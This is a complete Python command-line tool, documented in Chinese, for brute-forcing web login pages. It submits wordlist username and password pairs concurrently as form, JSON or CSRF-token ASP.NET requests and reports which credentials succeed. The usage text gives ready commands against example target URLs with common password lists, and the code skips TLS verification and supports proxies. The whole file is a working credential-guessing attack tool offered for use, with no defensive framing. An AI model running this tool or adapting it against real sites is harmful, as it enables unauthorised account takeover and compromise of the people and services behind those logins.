#!/usr/bin/env python3
"""
local-brute.py — 本地密码爆破工具

支持三种登录模式：
  mode=form      — 标准表单 POST（application/x-www-form-urlencoded）
  mode=json      — JSON API POST
  mode=csrf      — ASP.NET 需先GET获取CSRF token，再POST登录

用法:
  # 1. 简单表单爆破（form 风格）
  python local-brute.py --url http://target.com/manage.ashx \
    --mode form \
    --data "method=checkadminaccount&username=__USER__&password=__PASS__" \
    --users admin,test \
    --passwords top100.txt \
    --success "0" --fail "1"

  # 2. JSON API爆破（json 风格）
  python local-brute.py --url https://target.com/api/login \
    --mode json \
    --data '{"account":"__USER__","password":"__PASS__","loginorigin":"test"}' \
    --users admin,test \
    --passwords 123456,admin \
    --success '"errcode":0' --fail "用户账号无效"

  # 3. ASP.NET CSRF表单爆破（csrf 风格）
  python local-brute.py --url https://target.com/Home/Login \
    --mode csrf \
    --csrf-field __RequestVerificationToken \
    --csrf-regex '__RequestVerificationToken" value="([^"]+)"' \
    --data "account=__USER__&password=__PASS__&__RequestVerificationToken=__CSRF__" \
    --users admin.txt \
    --passwords passwords.txt

  # 4. 直接密码列表文件
  python local-brute.py --url http://target/login \
    --mode form --data "user=admin&pass=__PASS__" \
    --passwords rockyou100.txt

参数:
  --url         目标URL（必填）
  --mode        form / json / csrf（默认 form）
  --data        请求体，用 __USER__ / __PASS__ 占位
  --users       用户名列表（逗号分隔或文件路径）
  --passwords   密码列表（逗号分隔或文件路径）
  --success     登录成功标志（响应中包含此字符串）
  --fail        登录失败标志（可选，用于区分）
  --concurrent  并发数（默认10）
  --delay       每次请求延迟（秒，默认0）
  --timeout     超时秒数（默认10）
  --output      结果输出文件
  --cookie      自定义Cookie
  --header      自定义Header（可多个，格式 Key:Value）
"""

import os, sys, re, json, time, ssl
from urllib.request import Request, urlopen, ProxyHandler, build_opener, install_opener
from urllib.parse import urlencode
from urllib.error import URLError, HTTPError
from concurrent.futures import ThreadPoolExecutor, as_completed
import threading

def load_list(raw):
    """加载用户/密码列表: 逗号分隔字符串 或 文件路径"""
    if not raw:
        return []
    # 尝试作为文件加载
    if os.path.exists(raw):
        with open(raw, 'r', encoding='utf-8', errors='replace') as f:
            return [l.strip() for l in f if l.strip()]
    # 逗号分隔
    return [x.strip() for x in raw.split(',') if x.strip()]


def build_request(url, mode, data_raw, user, pwd, csrf_token, cookie, headers):
    """构建请求"""
    # 替换占位符
    body = data_raw.replace('__USER__', user).replace('__PASS__', pwd)
    if csrf_token:
        body = body.replace('__CSRF__', csrf_token)

    if mode == 'json':
        req = Request(url, data=body.encode('utf-8'), method='POST')
        req.add_header('Content-Type', 'application/json')
    elif mode == 'form' or mode == 'csrf':
        req = Request(url, data=body.encode('utf-8'), method='POST')
        req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    else:
        req = Request(url, method='GET')

    req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
    for h in headers:
        if ':' in h:
            k, v = h.split(':', 1)
            req.add_header(k.strip(), v.strip())

    if cookie:
        req.add_header('Cookie', cookie)

    return req


class BruteForce:
    def __init__(self, args):
        self.url = args['url']
        self.mode = args.get('mode', 'form')
        self.data = args.get('data', '')
        self.success_pattern = args.get('success', '')
        self.fail_pattern = args.get('fail', '')
        self.concurrent = int(args.get('concurrent', 10))
        self.delay = float(args.get('delay', 0))
        self.timeout = int(args.get('timeout', 10))
        self.output = args.get('output', '')
        self.cookie = args.get('cookie', '')
        self.headers = args.get('header', [])
        self.csrf_field = args.get('csrf_field', '')
        self.csrf_regex = args.get('csrf_regex', '')
        self.proxy = args.get('proxy', '')
        if self.proxy:
            proxy_support = ProxyHandler({'http': self.proxy, 'https': self.proxy})
            opener = build_opener(proxy_support)
            install_opener(opener)

        self.users = load_list(args.get('users', ''))
        self.passwords = load_list(args.get('passwords', ''))
        self.results = []
        self.lock = threading.Lock()
        self.found = threading.Event()
        self.total_combos = len(self.users) * len(self.passwords) if self.users else len(self.passwords)
        self.tested = 0

    def get_csrf_token(self):
        """获取CSRF token"""
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            req = Request(self.url, method='GET')
            req.add_header('User-Agent', 'Mozilla/5.0')
            resp = urlopen(req, timeout=self.timeout, context=ctx)
            html = resp.read().decode('utf-8', errors='replace')
            m = re.search(self.csrf_regex, html)
            if m:
                return m.group(1)
        except:
            pass
        return ''

    def test_login(self, user, pwd):
        """测试一组凭证"""
        csrf_token = ''
        if self.mode == 'csrf':
            csrf_token = self.get_csrf_token()

        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

            req = build_request(self.url, self.mode, self.data,
                                user, pwd, csrf_token,
                                self.cookie, self.headers)

            resp = urlopen(req, timeout=self.timeout, context=ctx)
            body = resp.read(1024).decode('utf-8', errors='replace')
            code = resp.status
            success = False

            if self.success_pattern and self.fail_pattern:
                # 明确指定了成功和失败标志
                if self.success_pattern in body:
                    success = True
                elif self.fail_pattern in body:
                    success = False
                else:
                    # 都没匹配到，标记为不确定
                    success = None
            elif self.success_pattern:
                success = self.success_pattern in body
            elif self.fail_pattern:
                success = self.fail_pattern not in body
            else:
                # 没有指定判断条件时，200且非空算成功
                success = code == 200 and len(body) > 0

            return success, code, body.strip()[:200]

        except HTTPError as e:
            body = ''
            try:
                body = e.read(200).decode('utf-8', errors='replace')[:200]
            except:
                pass
            success = (self.success_pattern and self.success_pattern in body)
            return success, e.code, body.strip()[:200]
        except Exception as e:
            return False, -1, str(e)[:200]

    def worker(self, user, pwd):
        """工作线程"""
        if self.found.is_set():
            return

        success, code, body = self.test_login(user, pwd)

        with self.lock:
            self.tested += 1
            count = self.tested
            total = self.total_combos

        if code >= 400:
            status = f'ERR{code}'
        elif success is True:
            status = 'SUCCESS'
        elif success is None:
            status = 'UNKNOWN'
        else:
            status = 'FAIL'

        bar = f'[{count}/{total}] {status:8s} {user}:{pwd[:20]}'
        if success is True:
            bar += f' → {body[:100]}'
            self.results.append((user, pwd, True, code, body))
            print(f'\n{"=" * 60}')
            print(f'  [!!] 成功! {user}:{pwd}')
            print(f'  响应: {body[:200]}')
            print(f'{"=" * 60}')
            self.found.set()
        elif success is None:
            bar += f' ? {body[:60]}'
            sys.stdout.write(f'\r{bar}')
            sys.stdout.flush()
            self.results.append((user, pwd, False, code, body))
        else:
            sys.stdout.write(f'\r  {bar}')
            sys.stdout.flush()
            self.results.append((user, pwd, False, code, body))

        if self.delay > 0:
            time.sleep(self.delay)

    def run(self):
        if not self.url:
            print('[ERROR] --url 必填')
            return

        # 生成组合
        combos = []
        if self.users:
            for u in self.users:
                for p in self.passwords:
                    combos.append((u, p))
        else:
            for p in self.passwords:
                combos.append(('', p))

        if not combos:
            print('[ERROR] 用户名或密码列表为空')
            return

        print(f'{"=" * 60}')
        print(f'  Local Brute Force')
        print(f'  目标: {self.url}')
        print(f'  模式: {self.mode}')
        print(f'  组合: {len(combos)} ({len(self.users)} users × {len(self.passwords)} pass)')
        print(f'  并发: {self.concurrent}')
        if self.success_pattern:
            print(f'  成功标志: {self.success_pattern}')
        if self.fail_pattern:
            print(f'  失败标志: {self.fail_pattern}')
        print(f'{"=" * 60}')

        start = time.time()

        with ThreadPoolExecutor(max_workers=self.concurrent) as ex:
            futs = []
            for user, pwd in combos:
                if self.found.is_set():
                    break
                futs.append(ex.submit(self.worker, user, pwd))

            for f in as_completed(futs):
                if self.found.is_set():
                    break

        elapsed = time.time() - start
        successes = [r for r in self.results if r[2]]

        print(f'\n{"=" * 60}')
        print(f'  完成! 耗时 {elapsed:.0f}s, 测试 {len(self.results)} 组')
        print(f'  成功: {len(successes)} / 失败: {len(self.results) - len(successes)}')
        print(f'{"=" * 60}')

        if successes:
            print(f'\n  成功凭证:')
            for u, p, _, c, b in successes:
                print(f'    {u}:{p}  (code={c})')

        # 保存结果
        if self.output:
            with open(self.output, 'w', encoding='utf-8') as f:
                f.write(f'Brute Force Results\n')
                f.write(f'Target: {self.url}\n')
                f.write(f'Tested: {len(self.results)} combinations\n')
                f.write(f'Success: {len(successes)}\n\n')
                for u, p, ok, c, b in self.results:
                    f.write(f'{"OK" if ok else "FAIL":4s} {u}:{p}  code={c}\n')
            print(f'\n[OK] 结果已保存: {self.output}')


if __name__ == '__main__':
    import argparse

    p = argparse.ArgumentParser(description='本地密码爆破工具')
    p.add_argument('--url', help='目标URL')
    p.add_argument('--mode', default='form', choices=['form', 'json', 'csrf'],
                   help='登录模式 (默认 form)')
    p.add_argument('--data', default='',
                   help='请求体，用 __USER__ / __PASS__ 占位')
    p.add_argument('--users', default='',
                   help='用户列表（逗号分隔或文件路径）')
    p.add_argument('--passwords', default='',
                   help='密码列表（逗号分隔或文件路径）')
    p.add_argument('--success', default='',
                   help='登录成功标志（响应包含此字符串）')
    p.add_argument('--fail', default='',
                   help='登录失败标志（可选，辅助判断）')
    p.add_argument('--concurrent', default='10', help='并发数')
    p.add_argument('--delay', default='0', help='请求间隔(秒)')
    p.add_argument('--timeout', default='10', help='超时(秒)')
    p.add_argument('--output', default='', help='结果输出文件')
    p.add_argument('--cookie', default='', help='自定义Cookie')
    p.add_argument('--header', action='append', default=[],
                   help='自定义Header (格式 Key:Value)')
    p.add_argument('--csrf-field', default='', help='CSRF字段名')
    p.add_argument('--csrf-regex', default='',
                   help='CSRF token正则 (示例: __RequestVerificationToken" value="([^"]+)"')
    p.add_argument('--once', metavar='USER:PASS',
                   help='单次测试一组凭证')
    p.add_argument('--proxy', default='',
                   help='代理地址，示例: http://127.0.0.1:8081')

    args = p.parse_args()
    cfg = vars(args)

    # 单次测试模式
    if cfg.get('once'):
        u, p = cfg['once'].split(':', 1)
        bf = BruteForce(cfg)
        success, code, body = bf.test_login(u, p)
        status = 'SUCCESS' if success else 'FAIL'
        print(f'{status} | {u}:{p} | code={code}')
        print(f'Response: {body[:300]}')
        sys.exit(0)

    if not cfg['url']:
        p.print_help()
        sys.exit(1)

    bf = BruteForce(cfg)
    bf.run()
